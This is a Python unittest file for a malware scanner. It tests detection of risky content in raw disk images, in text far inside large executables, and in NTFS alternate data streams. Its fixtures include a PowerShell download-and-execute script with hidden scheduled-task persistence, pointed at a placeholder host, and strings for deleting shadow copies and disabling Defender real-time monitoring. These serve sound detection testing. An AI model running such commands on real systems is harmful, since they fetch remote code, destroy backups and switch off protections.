# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Three places a file's contents were passed over without a word: a bare copy of a disk (.img), the text of a
program past its first 48 MB, and a file's alternate data streams (extra content NTFS keeps under the same name,
which Explorer does not show).

Every fixture is harmless text and bytes written to a temporary folder. Nothing is run or mounted."""
import os
import unittest
from unittest import mock

from tests import _env
import engine as E
import selftest
from tests.test_fp_fixes import pe
from tests.test_more_containers import BAD, BAD_FILES, GOOD_FILES, RISKY, fat_volume, mbr, scan, why, write, zip_bytes

SCRIPT = (b"$u='https://example.invalid/p.txt'\n$c=(New-Object Net.WebClient).DownloadString($u)\n"
          b"Invoke-Expression $c\nschtasks /create /tn Updater /tr \"powershell -w hidden -nop\" /sc onlogon\n")


class RawDisk(unittest.TestCase):
    def setUp(self):
        self.d = _env.work_dir('rawdisk')

    def test_a_bare_disk_copy_is_opened(self):
        for name, disk in (('stick.img', mbr(fat_volume(BAD_FILES))), ('floppy.ima', fat_volume(BAD_FILES))):
            r = scan(write(os.path.join(self.d, name), disk))
            self.assertEqual(r['kind'], 'rawdisk', name)
            self.assertIn('contains "run.bat"', why(r), name)
            self.assertIn(r['level'], RISKY, (name, why(r)))
            self.assertNotIn('virtual hard disk', why(r))       # Windows does not mount one on a double-click

    def test_a_harmless_one_is_clean(self):
        r = scan(write(os.path.join(self.d, 'ok.img'), mbr(fat_volume(GOOD_FILES))))
        self.assertEqual((r['level'], bool(r.get('incomplete'))), ('low', False), why(r))

    def test_other_files_with_those_names_are_not_taken_for_disks(self):
        for name, data in (('firmware.bin', os.urandom(4096)), ('photo.img', b'\xff\xd8\xff\xe0' + bytes(4096)),
                           ('empty.img', bytes(8192)), ('boot.img', bytes(510) + b'\x55\xaa' + bytes(4096))):
            self.assertNotEqual(scan(write(os.path.join(self.d, name), data))['kind'], 'rawdisk', name)

    def test_a_disk_under_another_ending_is_left_as_it_was(self):
        r = scan(write(os.path.join(self.d, 'notes.txt'), fat_volume(BAD_FILES)))
        self.assertNotEqual(r['kind'], 'rawdisk')

    def test_a_cut_short_disk_is_not_called_clean(self):
        whole = mbr(fat_volume(BAD_FILES))
        r = scan(write(os.path.join(self.d, 'cut.img'), whole[:6 * 512]))
        self.assertTrue(r['kind'] != 'rawdisk' or r.get('incomplete'), why(r))


class FarText(unittest.TestCase):
    def test_needles_are_found_in_any_piece_in_both_forms_and_across_a_join(self):
        step = 16 * E.MB
        data = bytearray(step * 2 + 4096)
        data[100:105] = b'ALPHA'
        data[step - 3:step + 3] = b'BRIDGE'                             # lies across two pieces
        wide = 'gamma'.encode('utf-16-le')
        data[step + 5000:step + 5000 + len(wide)] = wide
        got = E.far_hits(bytes(data), 0, len(data), {b'alpha', b'bridge', b'gamma', b'missing'})
        self.assertEqual(got, {b'alpha', b'bridge', b'gamma'})

    def test_nothing_before_the_start_or_after_the_end_counts(self):
        data = b'alpha' + bytes(1000) + b'beta' + bytes(1000) + b'gamma'
        self.assertEqual(E.far_hits(data, 600, 1500, {b'alpha', b'beta', b'gamma'}), {b'beta'})

    def test_a_program_is_rated_the_same_wherever_its_text_lies(self):
        text = b'vssadmin delete shadows /all /quiet\x00Set-MpPreference -DisableRealtimeMonitoring\x00'
        body = pe(['ExitProcess', 'GetModuleHandleW'], dll=False)
        d = _env.work_dir('fartext')
        reasons = lambda r: sorted(t for t in why(r).split(' | '))
        none = scan(write(os.path.join(d, 'none.exe'), body + bytes(8192 + len(text))))
        near = scan(write(os.path.join(d, 'near.exe'), body + text + bytes(8192)))
        self.assertNotEqual(reasons(near), reasons(none))               # the text is what the rules react to
        with mock.patch.object(E, 'STR_NEAR', len(body) + 2048):
            far = scan(write(os.path.join(d, 'far.exe'), body + bytes(8192) + text))
            with mock.patch.object(E, 'STR_FAR', len(body) + 4096):
                beyond = scan(write(os.path.join(d, 'beyond.exe'), body + bytes(8192) + text + b'\x00'))
        self.assertEqual(reasons(far), reasons(near))
        self.assertFalse(far.get('incomplete'), why(far))
        self.assertTrue(beyond.get('incomplete'), why(beyond))          # past the far limit the result says so
        self.assertIn("program's text", why(beyond))

    def test_a_signed_program_that_large_only_gets_a_detail(self):
        r = E.new_result('big.dll')
        r.update(kind='pe', text_cut=True, signed_valid=True, sig_discount=True)
        E.finalize(r)
        self.assertFalse(r.get('incomplete'))
        r = E.new_result('big.dll')
        r.update(kind='pe', text_cut=True, signed_valid=True, sig_discount=False)      # could not be checked for withdrawal
        E.finalize(r)
        self.assertTrue(r.get('incomplete'))


def streams_work(folder):
    p = os.path.join(folder, 'probe.txt')
    try:
        with open(p, 'w') as f:
            f.write('x')
        with open(p + ':probe', 'w') as f:
            f.write('y')
        return E.alt_streams(p) == [('probe', 1)]
    except OSError:
        return False


@unittest.skipUnless(os.name == 'nt', 'alternate data streams are an NTFS feature')
class Streams(unittest.TestCase):
    def setUp(self):
        self.d = _env.work_dir('streams')
        if not streams_work(self.d):
            self.skipTest('this drive keeps no alternate data streams')

    def carrier(self, name, stream, data, body=b'Shopping list: bread, milk, eggs. ' * 4):
        p = write(os.path.join(self.d, name), body)
        with open(f'{p}:{stream}', 'wb') as f:
            f.write(data)
        return p

    def test_a_program_in_a_stream_is_found_and_checked(self):
        r = scan(self.carrier('list.txt', 'tool.exe', selftest.fake_pe()))
        self.assertIn('a program is hidden in an alternate data stream of this file ("tool.exe")', why(r))
        self.assertIn(r['level'], RISKY, why(r))

    def test_a_program_in_a_stream_with_a_harmless_name_is_found_by_content(self):
        r = scan(self.carrier('list2.txt', 'notes', selftest.fake_pe()))
        self.assertIn('a program is hidden in an alternate data stream', why(r))

    def test_a_script_in_a_stream_is_found_by_name_or_by_what_it_does(self):
        r = scan(self.carrier('readme.txt', 'go.ps1', SCRIPT))
        self.assertIn('a script is hidden in an alternate data stream of this file ("go.ps1")', why(r))
        self.assertIn(r['level'], RISKY, why(r))
        r = scan(self.carrier('readme2.txt', 'x', SCRIPT))
        self.assertIn('holds something suspicious', why(r))
        self.assertIn(r['level'], RISKY, why(r))

    def test_ordinary_streams_change_nothing(self):
        plain = scan(write(os.path.join(self.d, 'plain.txt'), b'Shopping list: bread, milk, eggs. ' * 4))
        for stream, data in (('Zone.Identifier', b'[ZoneTransfer]\r\nZoneId=0\r\n'),
                             ('com.dropbox.attrs', b'\x0a\x12\x0a\x10' + os.urandom(16)),
                             ('comment', b'Checked by the allotment society treasurer, spring meeting.')):
            r = scan(self.carrier(f'ok-{stream}.txt', stream, data))
            self.assertEqual((r['score'], bool(r.get('incomplete'))), (plain['score'], False), (stream, why(r)))

    def test_full_scan_picks_up_a_harmless_looking_file_that_carries_a_program(self):
        p = self.carrier('holiday.jpg', 'x', selftest.fake_pe(), body=b'\xff\xd8\xff\xe0' + bytes(200))
        q = write(os.path.join(self.d, 'other.jpg'), b'\xff\xd8\xff\xe0' + bytes(200))
        found = set(E.iter_files(self.d, 99, E.BY_CONTENT))
        self.assertIn(p, found)
        self.assertNotIn(q, found)
        self.assertNotIn(p, set(E.iter_files(self.d, 99, True)))        # a scan by name still goes by name

    def test_listing_streams_never_raises(self):
        self.assertEqual(E.alt_streams(os.path.join(self.d, 'no-such-file')), [])
        self.assertEqual(E.alt_streams(''), [])


if __name__ == '__main__':
    unittest.main()
